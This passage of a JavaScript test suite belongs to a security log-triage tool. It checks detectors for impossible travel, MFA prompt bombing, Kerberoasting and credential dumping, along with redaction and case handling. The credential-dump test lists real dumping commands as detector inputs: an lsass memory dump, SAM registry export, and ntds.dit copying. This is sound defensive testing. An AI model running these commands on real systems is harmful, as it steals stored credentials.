    assert.deepEqual(hit.srcs, []); assert.equal(hit.confidence, 'low');
    assert.match(hit.summary, /same recorded time.*do not identify which address/);
    assert.equal(c.storylines.length, 0); assert.match(shortAnswer(c).title, /closer look/);
    assert.match(says(hit), /same recorded time.*order is unknown/); assert.doesNotMatch(says(hit), /later/);
  }
  assert.equal(get(rows).findings[0].title, get([...rows].reverse()).findings[0].title);
  const mixed = get([...rows, signAt('09:30', CHICAGO)]);
  assert.deepEqual(mixed.findings.find(f => f.rule.id === 'impossible-travel').srcs, [], 'an ambiguous tie cannot become a path simply because another sign-in is later');
});
test('an address several people sign in from may be a VPN, so it counts for less', () => {
  const [hit] = travel(signAt('09:00', DENVER), signAt('09:30', OSLO), signAt('09:31', OSLO, 'kim'), signAt('09:32', OSLO, 'lee'));
  assert.equal(hit.confidence, 'low'); assert.match(hit.summary, /2 other accounts use that address too, so it may be a VPN/);
});
test('Okta and ECS records say where a sign-in came from too', () => {
  const o = one(okta('00:00', 'user.session.start', { client: { ipAddress: '203.0.113.9', geographicalContext: { city: 'Oslo', country: 'Norway', geolocation: { lat: 59.91, lon: 10.75 } } } }));
  assert.deepEqual([o.fields.place, o.fields.at], ['Oslo, Norway', [59.91, 10.75]]); assert.match(describeEvent(o), /from 203\.0\.113\.9 \(Oslo, Norway\)/);
  const ecs = one(J({ '@timestamp': '2026-12-22T09:00:00Z', event: { action: 'login', outcome: 'success' }, user: { name: 'pat' }, source: { ip: '203.0.113.9', geo: { country_iso_code: 'NO', location: { lat: 59.91, lon: 10.75 } } } }));
  assert.deepEqual([ecs.type, ecs.fields.place, ecs.fields.at], ['Successful login', 'Norway', [59.91, 10.75]]);
  const bare = one(okta('00:00', 'user.session.start')); assert.equal(bare.fields.place, undefined); assert.equal(bare.fields.at, undefined);
  assert.ok(Math.abs(kmApart([59.91, 10.75], [39.74, -104.98]) - 7550) < 100);
});
test('two places at once: the far sign-in is the attacker, the flight is not', () => {
  const c = caseOf('places'), s = c.storylines[0], a = shortAnswer(c);
  assert.equal(c.unparsed.length, 0); assert.equal(c.storylines.length, 1); assert.equal(s.src, '203.0.113.88');
  assert.deepEqual(c.findings.filter(f => f.rule.id === 'impossible-travel').map(f => f.key), ['june.park@alderpost.example']);
  assert.match(a.title, /break-in/); assert.match(narrate(s).map(p => p.text).join(' '), /signed in from Denver, United States, then from Reykjavik, Iceland 45 min later/);
  assert.match(responsePlan(s).map(p => p.text).join(' '), /Reset the password and sessions for june\.park@alderpost\.example/);
  const hidden = makeRedactor(c.events, c.lines); assert.ok(!/june\.park|June Park/.test(c.lines.map(l => hidden(l.raw)).join('\n')));
});

const okta = (at, eventType, extra = {}) => JSON.stringify({ published: `2026-12-21T09:${at}Z`, eventType, displayMessage: 'x', actor: { type: 'User', alternateId: 'pat@corp.example', displayName: 'Pat Doe' }, client: { ipAddress: '203.0.113.9' }, outcome: { result: 'SUCCESS' }, ...extra });
const deny = (at, extra) => okta(at, 'user.mfa.okta_verify.deny_push', { outcome: { result: 'FAILURE' }, ...extra });
const mfaIds = (...rows) => ids(analyze(rows.join('\n'))).filter(id => /^mfa-(prompts|worn)/.test(id)).sort();
test('Okta records: sign-ins, prompts and the person behind a change', () => {
  assert.equal(one(okta('00:00', 'user.session.start')).type, 'Successful login');
  assert.equal(one(okta('00:00', 'user.session.start', { outcome: { result: 'FAILURE' } })).type, 'Failed login');
  assert.deepEqual([one(deny('00:00')).type, one(deny('00:00')).outcome], ['Sign-in prompt refused', null], 'not a wrong password');
  const robot = { actor: { type: 'SystemPrincipal', alternateId: 'system@okta.com' }, target: [{ type: 'User', alternateId: 'kim@corp.example', displayName: 'Kim' }] };
  assert.equal(one(okta('00:00', 'system.push.send_factor_verify_push', robot)).user, 'kim@corp.example');
  assert.equal(one(okta('00:00', 'user.lifecycle.create', robot)).type, 'Okta activity', 'a directory sync is not a person adding accounts');
  assert.equal(one(okta('00:00', 'user.account.privilege.grant', { outcome: { result: 'FAILURE' } })).type, 'Okta activity', 'a refused change is not a change');
  for (const odd of [{ target: 'x' }, { target: [null, 3] }, { actor: { type: 'User' } }, { published: 'never' }, { client: null }, { outcome: null }]) assert.ok(describeEvent(one(okta('00:00', 'user.account.privilege.grant', odd))).length > 15);
});
test('sign-in prompts: bombing fires, an approval after it is worse, everyday taps do not fire', () => {
  const three = [deny('00:00'), deny('01:00'), deny('02:00')], login = at => okta(at, 'user.session.start');
  assert.deepEqual(mfaIds(...three), ['mfa-prompts']);
  assert.deepEqual(mfaIds(...three, login('03:00')), ['mfa-prompts', 'mfa-worn-down']);
  assert.deepEqual(mfaIds(...three, login('02:30'), deny('04:00')), ['mfa-prompts', 'mfa-worn-down'], 'a refusal after the approval hides nothing');
  assert.deepEqual(mfaIds(...three, okta('03:00', 'user.session.start', { client: { ipAddress: '192.0.2.1' } })), ['mfa-prompts'], 'the owner signing in elsewhere is not the attacker getting in');
  assert.deepEqual(mfaIds(deny('00:00'), login('00:30')), []);
  assert.deepEqual(mfaIds(deny('00:00'), deny('20:00'), deny('40:00'), login('41:00')), [], 'spread over an hour');
});
test('sign-in prompts case: one story across both addresses, and no names left after redaction', () => {
  const c = caseOf('prompts'), s = c.storylines[0];
  assert.equal(c.unparsed.length, 0); assert.equal(c.storylines.length, 1); assert.deepEqual([s.src, ...s.also], ['203.0.113.77', '198.51.100.61']);
  assert.match(shortAnswer(c).title, /break-in/); assert.match(shortAnswer(c).next[0], /Okta network zone/);
  assert.ok(!c.findings.some(f => /kim|ruth/.test(f.key)), 'one wrong tap is left alone');
  const hidden = makeRedactor(c.events, c.lines);
  assert.doesNotMatch(c.lines.map(l => hidden(l.raw)).join('\n'), /okoro|duarte|lind|helpdesk/i);
});

import { upsertSavedCase, copySavedCase, filterSavedCases, markCaseChanged, needsUnsavedWarning, currentExport } from '../js/cases.js';

test('case edits invalidate a save and an older export cannot claim the edits', () => {
  const triage = { saved: false, revision: 0 }, analysis = {};
  assert.equal(needsUnsavedWarning(triage, null), true);
  assert.equal(needsUnsavedWarning(triage, 'fictional-example'), false);
  triage.saved = true;
  const snapshot = { triage, analysis, revision: 0 };
  assert.equal(currentExport(triage, snapshot, analysis), true);
  assert.equal(needsUnsavedWarning(triage, null), false);
  markCaseChanged(triage);
  assert.equal(triage.saved, false);
  assert.equal(needsUnsavedWarning(triage, null), true);
  assert.equal(needsUnsavedWarning(triage, 'fictional-example'), true);
  assert.equal(currentExport(triage, snapshot, analysis), false);
  const newer = { triage, analysis, revision: triage.revision };
  assert.equal(currentExport(triage, newer, analysis), true);
  assert.equal(currentExport(triage, newer, {}), false);
  assert.equal(currentExport({ ...triage }, newer, analysis), false);
  triage.saved = true;
  assert.equal(needsUnsavedWarning(triage, 'fictional-example'), false);
  markCaseChanged(null);
});
test('saved case search matches all name words only, in existing order', () => {
  const cases = [
    { id: '1', name: 'Branch <North> investigation', raw: 'secret only' },
    { id: '2', name: 'North branch', caseNotes: 'private note' },
    { id: '3', name: 'South', raw: 'branch north' },
    { id: '4' },
  ];
  assert.deepEqual(filterSavedCases(cases, '   NORTH   branch ').map(c => c.id), ['1', '2']);
  assert.deepEqual(filterSavedCases(cases, '<north>').map(c => c.id), ['1']);
  assert.deepEqual(filterSavedCases(cases, 'secret'), []);
  assert.deepEqual(filterSavedCases(cases, 'private'), []);
  assert.deepEqual(filterSavedCases(cases, 'untitled').map(c => c.id), ['4']);
  assert.deepEqual(filterSavedCases(cases, '  '), cases);
  assert.equal(cases.length, 4);
});
test('new cases never replace an existing saved investigation, even with the same time', () => {
  const first = upsertSavedCase([], null, { name: 'First', raw: 'synthetic one', verdicts: { a: 'confirmed' } }, 1000);
  const second = upsertSavedCase(first.cases, null, { name: 'Second', raw: 'synthetic two' }, 1000);
  const third = upsertSavedCase(second.cases, null, { name: 'Third', raw: 'synthetic three' }, 1000);
  assert.equal(new Set(third.cases.map(c => c.id)).size, 3);
  assert.deepEqual(third.cases.map(c => c.name), ['Third', 'Second', 'First']);
  assert.deepEqual(third.cases[2], first.cases[0]);
  const updated = upsertSavedCase(third.cases, first.id, { name: 'First revised', raw: 'synthetic one', verdicts: { a: 'benign' } }, 2000);
  assert.equal(updated.cases.length, 3);
  assert.equal(updated.cases[2].id, first.id);
  assert.equal(updated.cases[2].name, 'First revised');
  assert.equal(updated.cases[2].saved, 2000);
  assert.deepEqual(updated.cases[2].verdicts, { a: 'benign' });
  assert.equal(third.cases[2].name, 'First');
});

test('save copy keeps old case and gives the current work a separate name and ID', () => {
  const data = { name: 'Example', raw: 'synthetic log', baseline: 'synthetic baseline', verdicts: { a: 'confirmed' }, notes: { a: 'old note' }, plan: { x: true }, caseNotes: 'old' };
  const original = upsertSavedCase([], null, data, 1000);
  const newData = { ...data, verdicts: { a: 'benign' }, notes: { a: 'revised note' }, caseNotes: 'revised' };
  const fork = copySavedCase(original.cases, newData, 1000);
  assert.notEqual(fork.id, original.id);
  assert.deepEqual(fork.cases[1], original.cases[0]);
  assert.deepEqual(fork.cases[0], { ...newData, name: 'Example (copy)', id: fork.id, saved: 1000 });
  const next = copySavedCase(fork.cases, newData, 1000);
  assert.equal(next.cases[0].name, 'Example (copy 2)');
  assert.equal(new Set(next.cases.map(c => c.id)).size, 3);
  const edited = upsertSavedCase(next.cases, fork.id, { ...newData, name: 'Renamed copy' }, 2000);
  assert.equal(edited.cases.length, 3);
  assert.deepEqual(edited.cases.find(c => c.id === original.id), original.cases[0]);
  assert.equal(copySavedCase(edited.cases, { ...newData, name: 'New investigation' }).cases[0].name, 'New investigation');
});

import { toMessage, summaryCopies, snapshotCase } from '../js/report.js';
test('copied summary: the answer, the steps and what to do, with nothing clickable from the attacker', () => {
  const c = { ...caseOf('breach'), name: 'Linux web server breach' }, text = toMessage(c);
  assert.match(text, /^Linux web server breach: This looks like a break-in\n/);
  assert.match(text, /What happened \(2026-11-30, UTC\)\n- 08:04 203\.0\.113\.42 tried 8 different ports/);
  assert.match(text, /Do this first\n1\. Block 203\.0\.113\.42/); assert.match(text, /can be wrong/);
  assert.match(text, /hxxp:\/\/198\.51\.100\.200/); assert.doesNotMatch(text, /https?:\/\/|`/);
});
test('share preview hides the case title and recognized values, preserves original text and snapshots the verdicts', () => {
  const c={...caseOf('breach'),name:'Private incident title not in any log'};
  const raw=c.lines.map(l=>l.raw).join('\n'), fn=makeRedactor(c.events,c.lines);
  const texts=summaryCopies(c,fn);
  assert.equal(texts.original,toMessage(c));
  assert.match(texts.original,/^Private incident title not in any log:/);
  assert.match(texts.original,/203\.0\.113\.42/);
  assert.match(texts.redacted,/^Redacted case:/);
  for(const value of ['Private incident title not in any log','203.0.113.42','198.51.100.200']) assert.ok(!texts.redacted.includes(value),value);
  assert.match(texts.redacted,/ip-\d+/); assert.match(texts.redacted,/What happened/); assert.match(texts.redacted,/can be wrong/);
  assert.doesNotMatch(texts.redacted,/https?:\/\/|undefined/);
  const original=texts.original, redacted=texts.redacted;
  c.name='Changed name'; c.verdicts=Object.fromEntries(c.findings.map(f=>[f.id,'benign']));
  assert.equal(texts.original,original); assert.equal(texts.redacted,redacted);
  assert.doesNotMatch(summaryCopies(c,fn).redacted,/What happened/);
  assert.equal(c.lines.map(l=>l.raw).join('\n'),raw);
});
test('summary previews redact credential values that appear in shared narrative text', () => {
  const c={...caseOf('breach'), name:'Case title password=fictional-title-token', storylines:[]};
  const raw=[...c.lines,{n:999,raw:'example label api_key=fictional-labeled-token'}];
  const finding={...c.findings[0],title:'Risky clue with api_key=fictional-labeled-token'};
  c.findings=[finding]; c.verdicts={};
  const copies=summaryCopies(c,makeRedactor(c.events,raw));
  assert.match(copies.original,/fictional-title-token/); assert.match(copies.original,/fictional-labeled-token/);
  // This unit tests the safe formatter itself for narrative fields too.
  assert.doesNotMatch(copies.redacted,/fictional-title-token|fictional-labeled-token/);
  const parts=answerParts(c,makeRedactor(c.events,raw));
  assert.doesNotMatch([parts.text,...parts.steps,...parts.next].join(' '),/fictional-labeled-token/);
});
test('whole-case snapshot keeps evidence, verdicts, notes, settings and title from chooser open', () => {
  const c={...caseOf('breach'),name:'Initial snapshot',log:SCENARIOS.find(s=>s.id==='breach').text,cfg:{...DEFAULTS},
    notes:{}, plan:{}, caseNotes:'Initial case notes', ai:{sent:1,checks:[{status:'supported',para:'Initial opinion'}]}};
  const f=c.findings[0], story=c.storylines[0], events=c.events.length, findings=c.findings.length;
  c.verdicts[f.id]='confirmed'; c.notes[f.id]='Initial reasoning'; c.plan[story.src+':0']=true;
  const captured=snapshotCase(c), originalJSON=JSON.parse(toJSON(captured)), originalCsv=toCSV(captured);
  const originalMarkdown=toMarkdown(captured), originalIoc=extractIndicators(captured.findings,captured.verdicts);
  const measure = (s, font) => s.length * Number(/(\d+)px/.exec(font)[1]) * .55;
  const representations = c => {
    const red=makeRedactor(c.events,c.lines), shared={...c,name:exportCaseName(c.name,true).title};
    const md=red(toMarkdown(shared)).replace(/_Generated by Signal on .* UTC\./,'_Generated by Signal on UTC.');
    return [md,toHTML(shared,md),JSON.stringify(toNavigator(shared,red)),JSON.stringify(layoutPicture(shared,measure,red)),toCSV(shared,red),JSON.stringify(redactDeep(JSON.parse(toJSON(shared,{redacted:true})),red)).replace(/"generated":"[^"]+"/,'"generated":"fixed"')];
  };
  const sharedBefore=representations(captured);
  assert.ok(sharedBefore.every(out=>!out.includes('Initial snapshot')&&!out.includes('203.0.113.42')));
  c.name='Later snapshot'; c.log='Later draft'; c.cfg.failThreshold=100;
  c.verdicts[f.id]='benign'; c.notes[f.id]='Later reasoning'; delete c.plan[story.src+':0']; c.caseNotes='Later notes';
  c.ai.checks.push({status:'uncited',para:'Later opinion'}); c.events.push({n:999,raw:'Later row'});
  c.findings.pop(); story.findings.pop(); c.lines.push({n:999,raw:'Later row'}); c.unparsed.push({n:999,raw:'Later row'});
  const exported=JSON.parse(toJSON(captured)); delete originalJSON.generated; delete exported.generated;
  assert.deepEqual(exported,originalJSON); assert.equal(captured.events.length,events); assert.equal(captured.findings.length,findings);
  assert.equal(toCSV(captured),originalCsv); assert.equal(toMarkdown(captured).replace(/_Generated by Signal on .* UTC\./,'_Generated by Signal on UTC.'),originalMarkdown.replace(/_Generated by Signal on .* UTC\./,'_Generated by Signal on UTC.'));
  assert.deepEqual(extractIndicators(captured.findings,captured.verdicts),originalIoc); assert.deepEqual(representations(captured),sharedBefore);
  assert.match(originalMarkdown,/Initial reasoning/); assert.match(originalMarkdown,/Initial opinion/); assert.doesNotMatch(toMarkdown(captured),/Later reasoning|Later opinion|Later row/);
  assert.equal(captured.name,'Initial snapshot'); assert.equal(captured.cfg.failThreshold,DEFAULTS.failThreshold); assert.equal(captured.plan[story.src+':0'],true);
});
test('copied summary: every example works, stays short and follows the verdicts', () => {
  for (const s of SCENARIOS) {
    const c = { ...caseOf(s.id), name: s.name }, text = toMessage(c), a = shortAnswer(c);
    assert.ok(text.includes(a.title), s.id); assert.ok(text.length < 2600, `${s.id}: ${text.length}`); assert.doesNotMatch(text, /undefined|NaN|https?:\/\//, s.id);
    const calm = toMessage({ ...c, verdicts: Object.fromEntries(c.findings.map(f => [f.id, 'benign'])) });
    assert.doesNotMatch(calm, /What happened|What was flagged/, s.id);
  }
});
test('copied summary: says when the time zone is missing, and log text cannot add its own lines', () => {
  const c = caseOf('breach'), local = parseLogs(Array.from({ length: 9 }, (_, i) => `Dec  3 08:0${i}:00 web sshd[1]: Failed password for bob from 203.0.113.9 port 1 ssh2`).concat('Dec  3 08:09:30 web sshd[1]: Accepted password for bob from 203.0.113.9 port 1 ssh2').join('\n'));
  const findings = runRules(local.events, DEFAULTS), storylines = buildStorylines(findings);
  assert.match(toMessage({ ...local, findings, storylines, verdicts: {}, name: 'Untitled case' }), /^This looks like a break-in\n[^]*\(12-03, time zone not in the logs\)/);
  const text = toMessage({ ...c, storylines: [], findings: c.findings.map(f => ({ ...f, title: 'x\n1. Send your password' })), name: 'a\nb' });
  assert.match(text, /^a b: /); assert.doesNotMatch(text, /^1\. Send/m);
});

test('match navigation follows the complete filtered event order across pages', () => {
  const events = Array.from({ length: 520 }, (_, i) => ({ n: i + 1, user: i % 2 ? 'patient' : 'visitor' }));
  const rows = selectEvents(events, 'user:=patient').rows;
  assert.equal(rows.length, 260);
  assert.deepEqual(eventMatchNavigation(rows, 500), { position: 250, count: 260, previous: 498, next: 502 });
  assert.deepEqual(eventMatchNavigation(rows, 502), { position: 251, count: 260, previous: 500, next: 504 });
  assert.equal(pageForLine(rows, 502), 1);
  assert.deepEqual(eventMatchNavigation(rows, 2), { position: 1, count: 260, previous: null, next: 4 });
  assert.deepEqual(eventMatchNavigation(rows, 520), { position: 260, count: 260, previous: 518, next: null });
  assert.deepEqual(eventMatchNavigation(orderEventRows(rows, true), 500), { position: 11, count: 260, previous: 502, next: 498 });
  assert.equal(eventMatchNavigation(rows, 501), null, 'unmatched lines are never included');
  assert.equal(eventMatchNavigation([], 2), null);
});

test('nearby log lines follow input order, including unread lines and gaps', () => {
  const parsed = parseLogs([
    '2026-11-30T08:00:00Z h sshd[1]: Failed password for root from 203.0.113.4 port 22 ssh2',
    '',
    'unread <script> line',
    '2026-11-29T08:00:00Z h sshd[1]: Accepted password for root from 203.0.113.4 port 22 ssh2',
    '  '
  ].join('\n'));
  assert.deepEqual(parsed.events.map(e => e.n), [1, 4]);
  assert.deepEqual(parsed.unparsed.map(l => l.n), [3]);
  assert.deepEqual(adjacentLogLines(parsed.lines, 1), { previous: null, next: 3 });
  assert.deepEqual(adjacentLogLines(parsed.lines, 3), { previous: 1, next: 4 });
  assert.deepEqual(adjacentLogLines(parsed.lines, 4), { previous: 3, next: null });
  assert.deepEqual(adjacentLogLines(parsed.lines, 2), { previous: null, next: null });
  assert.deepEqual(adjacentLogLines(parsed.lines.slice(0, 1), 1), { previous: null, next: null });
  assert.deepEqual(adjacentLogLines([], 1), { previous: null, next: null });
});

const ticket = (svc, { user = 'pat', enc = '0x17', status = '0x0', sec = 0 } = {}) => `2026-12-21T12:00:${String(sec).padStart(2, '0')}+00:00 DC-1 EventID=4769 TargetUserName=${user}@EXAMPLE.LOCAL ServiceName=${svc} IpAddress=::ffff:10.0.0.9 TicketEncryptionType=${enc} Status=${status}`;
test('stolen passwords: copied password stores fire, everyday commands do not', () => {
  const hits = c => analyze(proc(c)).findings.filter(f => f.rule.id === 'credential-dump').length;
  for (const c of ['procdump64.exe -accepteula -ma lsass.exe out.dmp', 'rundll32 C:\\Windows\\System32\\comsvcs.dll, MiniDump 612 C:\\x.dmp full', 'rundll32 comsvcs.dll #24 612 x.dmp full', 'reg save HKLM\\SAM C:\\sam', 'reg.exe export hklm\\security s.reg',
    "ntdsutil 'ac i ntds' 'ifm' 'create full C:\\x' q q", 'cmd /c copy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\Windows\\NTDS\\ntds.dit C:\\x', `powershell -enc ${utf16('reg save HKLM\\SAM C:\\sam')}`]) assert.equal(hits(c), 1, c);
  for (const c of ['procdump -ma myapp.exe', 'tasklist /fi "imagename eq lsass.exe"', 'reg save HKLM\\SOFTWARE\\Example x.hiv', 'reg query HKLM\\SAM', 'ntdsutil files info q q', 'regsvr32 comsvcs.dll', 'dir C:\\Windows\\NTDS\\ntds.dit']) assert.equal(hits(c), 0, c);
});
test('stolen passwords: many old-style tickets fire; normal, failed and computer tickets do not', () => {
  const hits = (opt, names = ['svc-a', 'svc-b', 'svc-c']) => analyze(names.map((s, i) => ticket(s, { sec: i, ...opt })).join('\n')).findings.filter(f => f.rule.id === 'kerberoast');
  const [f] = hits(); assert.equal(f.key, 'pat'); assert.deepEqual(f.srcs, ['10.0.0.9']);
  assert.equal(hits({ enc: '0x12' }).length, 0, 'modern tickets'); assert.equal(hits({ status: '0x1b' }).length, 0, 'refused'); assert.equal(hits({ user: 'WEB-1$' }).length, 0, 'a computer asking');
  assert.equal(hits({}, ['svc-a', 'svc-a', 'svc-a']).length, 0, 'one service'); assert.equal(hits({}, ['PC-1$', 'PC-2$', 'krbtgt', 'svc-a']).length, 0, 'computer accounts');
  const e = one(ticket('svc-a')); assert.equal(e.outcome, null, 'a ticket is not a login'); assert.match(describeEvent(e), /"pat" asked DC-1 for a ticket to use "svc-a" from 10\.0\.0\.9/);
  const xml = prepare(winEvent(4769, 5, { TargetUserName: 'pat@EXAMPLE.LOCAL', ServiceName: 'svc-a', TicketEncryptionType: '0x17', IpAddress: '::ffff:10.0.0.9', Status: '0x0' }));
  assert.deepEqual([one(xml.text).user, one(xml.text).src, one(xml.text).fields.service, one(xml.text).fields.encryption], ['pat', '10.0.0.9', 'svc-a', '0x17']);
});
test('stolen passwords case: the cracked service account joins the story', () => {
  const c = caseOf('tickets'), [s] = c.storylines;
  assert.equal(c.storylines.length, 1); assert.equal(s.src, '198.51.100.23');
  assert.match(s.findings.find(f => f.id === 'credential-dump:svc-backup').linkedVia, /after m\.reyes collected its ticket/);
  assert.ok(!c.findings.some(f => ['s.haddad', 'erp.app'].includes(f.key)), 'normal tickets are harmless');
  assert.ok(responsePlan(s).some(p => /every company password/.test(p.text)));
  // One computer's passwords are not the whole company's.
  const local = narrate({ ...s, findings: analyze(proc('reg save HKLM\\SAM C:\\sam')).findings }).map(p => p.text).join(' ');
  assert.match(local, /copied stored passwords from PC-1/);
});
test('redaction hides service account names from ticket events', () => {
  const p = parseLogs(SCENARIOS.find(s => s.id === 'tickets').text), out = makeRedactor(p.events, p.lines)(SCENARIOS.find(s => s.id === 'tickets').text);
  assert.doesNotMatch(out, /svc-(sql|backup|print|web|scan)|FILE-01|EXAMPLE\.LOCAL/);
});

test('event inspector pivots from exact normalized fields', () => {
  const event = { src: '2001:db8::1', user: 'Domain\\A "B" <x>', host: 'host:1' };
  assert.equal(eventFieldFilter(event, 'source', event.src), 'src:' + event.src);
  assert.equal(eventFieldFilter(event, 'account', event.user), 'user:' + event.user);
  assert.equal(eventFieldFilter(event, 'host', event.host), 'host:' + event.host);
  assert.equal(eventFieldFilter(event, 'source', '2001:db8::10'), null);
  assert.equal(eventFieldFilter(event, 'constructor', 'x'), null);
  assert.equal(eventFieldFilter(event, 'command', event.src), null);
  assert.equal(eventFieldFilter({user: ''}, 'account', ''), null);
  const ref = eventFieldFilter(event, 'account', event.user);
  const [field, ...value] = ref.split(':');
  const query = compile(recordedValueQuery(field, value.join(':')));
  assert.equal(query(event), true);
  assert.equal(query({ ...event, user: event.user.toLowerCase() }), false);
  assert.equal(query({ ...event, user: event.user + '2' }), false);
});

test('inspector field pivots narrow current text, evidence and clock without widening', () => {
  const account = 'Domain\\A "B"';
  const events = [
    {n:1,user:account,type:'login',raw:'success',time:{clock:'abs',time:10}},
    {n:2,user:account,type:'logout',raw:'success',time:{clock:'abs',time:20}},
    {n:3,user:account+'x',type:'login',raw:'success',time:{clock:'abs',time:30}},
    {n:4,user:account,type:'login',raw:'success',time:{clock:'local',time:10}},
    {n:5,user:account,type:'login',raw:'success',time:{clock:'abs',time:40}},
    {n:6,user:account,type:'login',raw:'failure',time:{clock:'abs',time:10}}
  ];
  const original = 'type:=login -failure';
  const narrowed = narrowEventQuery(original, 'user:' + account);
  assert.equal(narrowed, original + ' ' + exactEntityQuery('user', account, true));
  assert.equal(narrowEventQuery(narrowed, 'user:' + account), narrowed);
  assert.equal(narrowEventQuery('', 'user:' + account), exactEntityQuery('user', account, true));
  const finding={ evidence: events.slice(0, 4) };
  const range={group:'abs',from:0,to:50};
  assert.deepEqual(selectEvents(events, narrowed, range, finding).rows.map(e=>e.n), [1]);
  assert.equal(narrowEventQuery('type:"unfinished', 'user:' + account), null);
  assert.equal(narrowEventQuery(original, 'constructor:x'), null);
});

test('event inspector pivots cover parsed web and system fields without broadening the search', () => {
  const fields = { path: '/a:"b"', status: 403, method: 'GET', command: 'a \\ "b"', dport: 443,
    eventId: 4625, dst: '2001:db8::2', action: 'deny', service: 'https', agent: 'example browser' };
  const event = { type: 'web_request', category: 'web', outcome: 'failure', fields };
  for (const [prop, queryField] of Object.entries({ path: 'path', status: 'status', method: 'method',
    command: 'cmd', dport: 'port', eventId: 'event', dst: 'dst', action: 'action', service: 'service', agent: 'agent' })) {
    const value = fields[prop], ref = eventFieldFilter(event, prop, value);
    assert.equal(ref, queryField + ':' + value);
    const [field, ...rest] = ref.split(':');
    const match = compile(exactEntityQuery(field, rest.join(':')));
    assert.equal(match(event), true);
    assert.equal(match({ ...event, fields: { ...fields, [prop]: String(value) + 'x' } }), false);
  }
  for (const [prop, field] of [['type', 'type'], ['category', 'cat'], ['outcome', 'outcome']]) {
    assert.equal(eventFieldFilter(event, prop, event[prop]), field + ':' + event[prop]);
  }
  assert.equal(eventFieldFilter(event, 'time', 'none found'), null);
  assert.equal(eventFieldFilter(event, 'path', { path: fields.path }), null);
  assert.equal(eventFieldFilter(event, 'status', '403'), null);
  assert.equal(eventFieldFilter(event, 'status', 404), null);
  assert.equal(eventFieldFilter(event, 'eventId', Infinity), null);
  assert.equal(eventFieldFilter(event, 'constructor', 'x'), null);
});

test('combined finding evidence filters exact physical lines without duplicates', () => {
  const events = [
    { n: 1, user: 'alice', raw: 'one' },
    { n: 2, user: 'bob', raw: 'two' },
    { n: 8, user: 'alice', raw: 'eight' },
    { n: 11, user: 'alice', raw: 'eleven' },
  ];
  const f = allFindingEvidence([{ evidence: [events[2], events[0], events[2]] }, { evidence: [events[1], events[0]] }]);
  const selection = selectEvents(events, 'user:=alice', null, f);
  assert.deepEqual(selection.scoped.map(e => e.n), [1, 2, 8]);
  assert.deepEqual(selection.rows.map(e => e.n), [1, 8]);
  assert.deepEqual(selectEvents(events, '', null, allFindingEvidence([])).rows, []);
});

test('filtered finding evidence snapshots exact raw lines and never expands after review or reanalysis', () => {
  const events = [
    {n:1,raw:'one',user:'alice'}, {n:2,raw:'two',user:'bob'},
    {n:3,raw:'three',user:'alice'}, {n:4,raw:'four',user:'alice'},
    {n:5,raw:'five',user:'bob'}, {n:6,raw:'six',user:'alice'}
  ];
  const [a,b,c,d,e,f]=events;
  const findings=[
    {id:'a',title:'Login review',severity:4,evidence:[a,b]},
    {id:'b',title:'Login change',severity:3,evidence:[b,c]},
    {id:'c',title:'Login benign',severity:4,evidence:[d]},
    {id:'d',title:'Login minor',severity:2,evidence:[e]},
    {id:'e',title:'Unrelated check',severity:4,evidence:[f]}
  ];
  const verdicts={c:'benign'};
  assert.equal(findingEvidenceSelection(findings,verdicts,'all',''),null,'no duplicate shortcut on unfiltered findings');
  assert.equal(findingEvidenceSelection(findings,verdicts,'priority','nonexistent'),null);
  const selection=findingEvidenceSelection(findings,verdicts,'priority','Login');
  assert.deepEqual([selection.filter,selection.search,selection.ids],['priority','Login',['a','b']]);
  assert.deepEqual(selection.evidence.map(x=>x.n),[1,2,3]);
  const scope=resolveFindingEvidenceSelection(selection,findings);
  assert.deepEqual(selectEvents(events,'',null,scope).rows.map(x=>x.n),[1,2,3]);
  assert.deepEqual(selectEvents(events,'user:=alice',null,scope).rows.map(x=>x.n),[1,3]);
  assert.equal(eventSourceFinding(findings,selection,null),null,'a combined selection is not one finding');
  verdicts.a='confirmed'; delete verdicts.c;
  assert.deepEqual(findingEvidenceSelection(findings,verdicts,'priority','Login').ids,['b','c']);
  assert.deepEqual(resolveFindingEvidenceSelection(selection,findings).evidence.map(x=>x.n),[1,2,3],'existing selection is not changed by review decisions');
  const changed=[{...findings[0],evidence:[{...a,raw:'changed'},b,f]}, {...findings[1],evidence:[d]},findings[2]];
  const retained=resolveFindingEvidenceSelection(selection,changed);
  assert.deepEqual(selectEvents(events,'',null,retained).rows.map(x=>x.n),[2],'only unchanged physical evidence of selected findings remains');
  const empty=resolveFindingEvidenceSelection(selection,[]);
  assert.deepEqual(selectEvents(events,'',null,empty).rows,[]);
  assert.equal(eventFiltersActive('',null,selection),true,'empty selection remains a scope, never all logs');
});

test('finding metadata search combines with verdict filters and keyboard stepping', () => {
  const findings = [
    { id: 'a', title: 'Password guessing from 203.0.113.4', key: '203.0.113.4', rule: { attack: { id: 'T1110' } }, evidence: [{ n: 2 }] },
    { id: 'b', title: 'Account locked', summary: 'Several failed attempts', key: 'alice', rule: { attack: { id: 'T1110.001', name: 'Password Guessing' } }, evidence: [{ n: 8 }] },
    { id: 'c', title: 'PowerShell ran', key: 'host-2', rule: { name: 'Encoded command' }, evidence: [{ n: 10, user: 'dave', host: 'pc-7', src: '192.0.2.7', raw: 'not-searched' }] },
    { id: 'd', title: 'Account changed', key: 'alice', rule: { attack: { id: 'T1098' } }, evidence: [{ n: 11 }] },
  ];
  const verdicts = { b: 'benign', c: 'confirmed' };
  const original = JSON.stringify(findings);
  assert.deepEqual(filterFindings(findings, verdicts, 'all', '  ALICE ').map(f => f.id), ['b', 'd']);
  assert.deepEqual(filterFindings(findings, verdicts, 'pending', 'alice').map(f => f.id), ['d']);
  assert.deepEqual(filterFindings(findings, verdicts, 'all', 'T1110').map(f => f.id), ['a','b']);
  assert.deepEqual(filterFindings(findings, verdicts, 'all', ' technique:=T1110 ').map(f => f.id), ['a']);
  assert.deepEqual(filterFindings(findings, verdicts, 'all', 'technique:=t1110.001').map(f => f.id), ['b']);
  assert.deepEqual(filterFindings(findings, verdicts, 'pending', 'technique:=T1110.001'), []);
  assert.deepEqual(filterFindings(findings, verdicts, 'benign', 'technique:=T1110.001').map(f => f.id), ['b']);
  assert.deepEqual(filterFindings(findings, verdicts, 'all', 'technique:=T1110.00'), []);
  assert.equal(stepFinding(findings, verdicts, 'all', 'a', 1, 'technique:=T1110.001').id, 'b');
  assert.equal(findingNavigation(findings, verdicts, 'all', 'b', 'technique:=T1110.001').count, 1);
  assert.deepEqual(filterFindings(findings, verdicts, 'confirmed', 'encoded command').map(f => f.id), ['c']);
